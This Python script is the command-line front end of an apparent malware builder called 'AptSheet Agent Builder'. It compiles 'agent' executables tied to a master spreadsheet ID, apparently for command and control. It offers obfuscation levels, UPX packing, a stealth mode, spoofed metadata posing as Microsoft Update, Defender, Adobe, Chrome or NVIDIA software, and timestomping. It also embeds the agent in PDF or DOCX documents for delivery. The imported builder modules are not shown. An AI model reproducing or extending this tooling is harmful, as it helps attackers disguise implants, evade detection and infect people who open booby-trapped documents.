#!/usr/bin/env python3
"""
CLI interface for building agents
"""
import argparse
import sys
import json
from pathlib import Path
_project_root = str(Path(__file__).parent.parent)
if _project_root not in sys.path:
    sys.path.insert(0, _project_root)

from builder.compiler import AgentBuilder, StealthyBuilder
from builder.embedders import PDFEmbedder, DocxEmbedder
from builder.metadata_spoofing import MetadataSpoofing, Timestomping
from common.utils import get_timestamp


def build_command(args):
    """Build agent executable"""
    print("🔨 Building Agent Executable")
    print("="*60)

    # Prepare config
    config = {
        'master_sheet_id': args.master_sheet,
        'obfuscation_level': args.obfuscation,
        'name': args.name,
        'add_upx': args.upx,
        'stealth_mode': args.stealth,
        'metadata_template': args.metadata_template,
        'timestomp': args.timestomp,
    }

    # Optional icon
    if args.icon:
        config['icon'] = args.icon

    # Choose builder
    if args.stealth:
        builder = StealthyBuilder(config)
    else:
        builder = AgentBuilder(config)

    # Build
    if args.all_platforms:
        print("\n[*] Building for all platforms...")
        results = builder.build_all_platforms()

        print("\n📦 Build Summary:")
        for result in results:
            if result['success']:
                print(f"  ✅ {result['platform']}: {result['output_file']}")
            else:
                print(f"  ❌ {result['platform']}: {result.get('error')}")

    else:
        result = builder.build(platform=args.platform, arch=args.arch)

        if result['success']:
            print("\n✅ Build successful!")
            print(f"📦 Binary: {result['output_file']}")
            print(f"📊 Size: {result['size_mb']:.2f} MB")
            print(f"🔒 SHA256: {result['sha256'][:32]}...")
        else:
            print(f"\n❌ Build failed: {result.get('error')}")
            return 1

    return 0


def embed_command(args):
    """Embed agent in document"""
    print(f"📄 Embedding Agent in {args.type.upper()}")
    print("="*60)

    if not Path(args.agent).exists():
        print(f"❌ Agent file not found: {args.agent}")
        return 1

    if args.type == 'pdf':
        embedder = PDFEmbedder()
        output = embedder.embed(args.agent, args.template, args.output)
    elif args.type == 'docx':
        embedder = DocxEmbedder()
        output = embedder.embed(args.agent, args.template, args.output)
    else:
        print(f"❌ Unknown type: {args.type}")
        return 1

    if output:
        print(f"\n✅ Embedded successfully!")
        print(f"📄 Output: {output}")
        return 0
    else:
        print(f"\n❌ Embedding failed")
        return 1


def list_command(args):
    """List built agents"""
    build_dir = Path('build_output/dist')

    if not build_dir.exists():
        print("No builds found.")
        return 0

    print("📦 Built Agents:")
    print("="*60)

    for file in build_dir.glob('*'):
        if file.is_file() and not file.suffix == '.json':
            # Try to load metadata
            metadata_file = file.with_suffix('.json')
            if metadata_file.exists():
                with open(metadata_file, 'r') as f:
                    metadata = json.load(f)

                print(f"\n{file.name}")
                print(f"  Platform: {metadata.get('platform', 'unknown')}")
                print(f"  Size: {metadata.get('size_mb', 0):.2f} MB")
                print(f"  SHA256: {metadata.get('sha256', '')[:32]}...")
                print(f"  Built: {metadata.get('build_time', 'unknown')}")
            else:
                print(f"\n{file.name}")
                print(f"  Size: {file.stat().st_size / (1024*1024):.2f} MB")

    return 0


def main():
    parser = argparse.ArgumentParser(
        description='AptSheet Agent Builder',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Examples:
  # Build for current platform
  python builder/build_cli.py build

  # Build for Windows with maximum obfuscation
  python builder/build_cli.py build --platform windows --obfuscation 3 --stealth

  # Build for all platforms
  python builder/build_cli.py build --all-platforms

  # Embed agent in PDF
  python builder/build_cli.py embed pdf agent.exe report.pdf

  # List built agents
  python builder/build_cli.py list
        '''
    )

    subparsers = parser.add_subparsers(dest='command', help='Command to execute')

    # Build command
    build_parser = subparsers.add_parser('build', help='Build agent executable')
    build_parser.add_argument('--platform', choices=['windows', 'linux', 'darwin', 'current'],
                             default='current', help='Target platform')
    build_parser.add_argument('--arch', choices=['x64', 'x86'], default='x64',
                             help='Target architecture')
    build_parser.add_argument('--obfuscation', type=int, choices=[1, 2, 3], default=2,
                             help='Obfuscation level (1=basic, 2=medium, 3=maximum)')
    build_parser.add_argument('--master-sheet', required=True,
                             help='Master sheet ID')
    build_parser.add_argument('--name', default='agent',
                             help='Output binary name')
    build_parser.add_argument('--icon', help='Path to icon file (.ico for Windows)')
    build_parser.add_argument('--upx', action='store_true', default=True,
                             help='Use UPX compression')
    build_parser.add_argument('--stealth', action='store_true',
                             help='Maximum stealth mode')
    build_parser.add_argument('--all-platforms', action='store_true',
                             help='Build for all platforms')
    build_parser.add_argument('--metadata-template',
                             choices=['microsoft_update', 'microsoft_defender', 'adobe_updater',
                                     'chrome_updater', 'nvidia_driver', 'generic_system', 'none'],
                             default='microsoft_update',
                             help='Metadata spoofing template (use "none" to disable)')
    build_parser.add_argument('--timestomp', action='store_true', default=True,
                             help='Apply timestomping to make file appear older')
    build_parser.set_defaults(func=build_command)

    # Embed command
    embed_parser = subparsers.add_parser('embed', help='Embed agent in document')
    embed_parser.add_argument('type', choices=['pdf', 'docx'], help='Document type')
    embed_parser.add_argument('agent', help='Path to agent executable')
    embed_parser.add_argument('template', help='Path to template document')
    embed_parser.add_argument('--output', '-o', help='Output file path')
    embed_parser.set_defaults(func=embed_command)

    # List command
    list_parser = subparsers.add_parser('list', help='List built agents')
    list_parser.set_defaults(func=list_command)

    args = parser.parse_args()

    if not args.command:
        parser.print_help()
        return 1

    return args.func(args)


if __name__ == '__main__':
    sys.exit(main())
